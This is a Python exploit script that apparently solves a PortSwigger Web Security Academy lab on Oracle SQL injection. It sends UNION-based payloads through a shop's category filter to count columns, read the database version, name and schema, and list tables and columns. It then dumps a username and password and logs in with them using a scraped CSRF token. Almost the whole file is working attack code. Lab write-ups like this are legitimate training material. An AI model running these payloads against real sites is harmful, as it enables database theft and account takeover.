# python sql_injection_solution_6.py -t https://0af800e50387890b80cb08cb00ad003a.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import urllib.parse
import argparse

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )
        self.num_column = 0
        self.string_columns = []
        self.database_name = ''
        self.database_version = ''
        self.owner_user = ''
        self.database_tables = []
        self.database_tables_owner = []
        self.database_columns_name = []

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def find_column(self):
        i = 1
        while True:
            sqli_payload = f"Gifts' ORDER BY {i} --"
            print(f"[-] DEBUG: {sqli_payload}")
            url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")
            res = self.session.get(url)
            if res.status_code == 500:
                self.num_column = i - 1
                return self.num_column
            i += 1

    def find_column_type_string(self):
        num_column = self.find_column()
        print(f"[*] Found {num_column} columns in query")

        for i in range(1, num_column + 1):
            # Tạo list NULL, thay vị trí thứ i bằng 'a'
            columns = ['NULL'] * num_column
            columns[i - 1] = "'a'"  # chú ý: cần quote cho string literal chuỗi
            sqli_payload = f"Gifts' UNION SELECT {', '.join(columns)} FROM dual--"
            print(f"[-] DEBUG: {sqli_payload}")
            url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")

            res = self.session.get(url)

            # Nếu không có lỗi 500 và response chứa 'a' → cột này là string
            if res.status_code != 500:
                # Kiểm tra thêm: response có chứa 'a' không (tránh false positive)
                # Có thể dùng marker đặc biệt để chắc chắn hơn
                self.string_columns.append(i)
                print(f"[+] Column {i} is string-compatible")

        return self.string_columns

    def extract_database_version(self):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || banner FROM v$version --"
        print(f"[-] DEBUG: {sqli_payload}")
        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=Results:\s).*(?=<\/td>)", res.text)
        self.database_version = match
        return self.database_version

    def extract_database_name(self):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || ora_database_name FROM dual --"
        print(f"[-] DEBUG: {sqli_payload}")
        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=Results:\s).*(?=<\/td>)", res.text)
        self.database_name = match[0]
        return self.database_name

    def extract_user_owner(self):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || SYS_CONTEXT('USERENV', 'CURRENT_SCHEMA') FROM dual --"
        print(f"[-] DEBUG: {sqli_payload}")
        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
        self.owner_user = match[0]
        return self.owner_user

    def extract_tables_name_owner(self, owner_user):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='{owner_user}' --"
        print(f"[-] DEBUG: {sqli_payload}")
        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
        self.database_tables_owner = [t.strip() for t in match[0].split(',') if t.strip()]
        return self.database_tables_owner

    def extract_tables_name(self):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM all_tables --"
        print(f"[-] DEBUG: {sqli_payload}")
        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
        self.database_tables = [t.strip() for t in match[0].split(',') if t.strip()]
        return self.database_tables

    def extract_columns_name(self, table, owner_user):
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name='{table}' AND owner='{owner_user}' --"
        print(f"[-] DEBUG: {sqli_payload}")
        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")
        res = self.session.get(url)

        match = re.findall(r"(?<=<td>Results:\s).*?(?=</td>)", res.text)
        self.database_columns_name = [t.strip() for t in match[0].split(',') if t.strip()]
        return self.database_columns_name

    def extract_users_data(self):
        username_column = self.database_columns_name[2]
        password_column = self.database_columns_name[1]
        print(f"[*] Using columns: {username_column}, {password_column}")

        user_table = self.database_tables_owner[1]
        print(f"[*] Onwer table: {user_table}")


        """
        99' UNION SELECT NULL, USERNAME_XWCSPR || '~' || PASSWORD_QDOOMQ FROM (SELECT USERNAME_XWCSPR, PASSWORD_QDOOMQ, ROWNUM AS rn FROM (SELECT USERNAME_XWCSPR, PASSWORD_QDOOMQ FROM USERS_WPOTQL ORDER BY USERNAME_XWCSPR) WHERE ROWNUM <= 1) WHERE rn = 1 --
        """
        sqli_payload = f"99' UNION SELECT NULL, 'Results: ' || {username_column} || '~' || {password_column} FROM (SELECT {username_column}, {password_column}, ROWNUM AS rn FROM (SELECT {username_column}, {password_column} FROM {user_table} ORDER BY {username_column}) WHERE ROWNUM <= 1) WHERE rn = 1 --"

        url_encode_sqli_payload = urllib.parse.quote_plus(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'
        print(f"[-] DEBUG: {url}")

        res = self.session.get(url)

        match = re.findall(r'(?<=Results:\s).*(?=<\/td>)', res.text)
        username = match[0].split('~')[0]
        password = match[0].split('~')[1]

        return username, password

    def login(self, username, password):
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection attack, listing the database contents on Oracle")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    print(f"[*] Results exploit")

    exploit_bot.find_column()
    print(f"[*] Number of column in query: {exploit_bot.num_column}")

    exploit_bot.find_column_type_string()
    print(f"[*] Column row type string: {exploit_bot.string_columns}")

    exploit_bot.extract_database_version()
    print(f"[*] Database version:")
    for row in exploit_bot.database_version:
        print(f"{row}")


    exploit_bot.extract_database_name()
    print(f"[*] Database name: {exploit_bot.database_name}")

    exploit_bot.extract_user_owner()
    print(f"[*] Owner user: {exploit_bot.owner_user}")

    exploit_bot.extract_tables_name_owner(owner_user=exploit_bot.owner_user)
    print(f"[*] Owner tables: {exploit_bot.database_tables_owner}")
    
    exploit_bot.extract_tables_name()
    print(f"[*] Database tables name: {exploit_bot.database_tables}")
    
    exploit_bot.extract_columns_name(owner_user=exploit_bot.owner_user, table=exploit_bot.database_tables_owner[1])
    print(f"[*] Columns name: {exploit_bot.database_columns_name}")


    username, password = exploit_bot.extract_users_data()
    exploit_bot.login(username=username, password=password)

if __name__ == "__main__":
    main()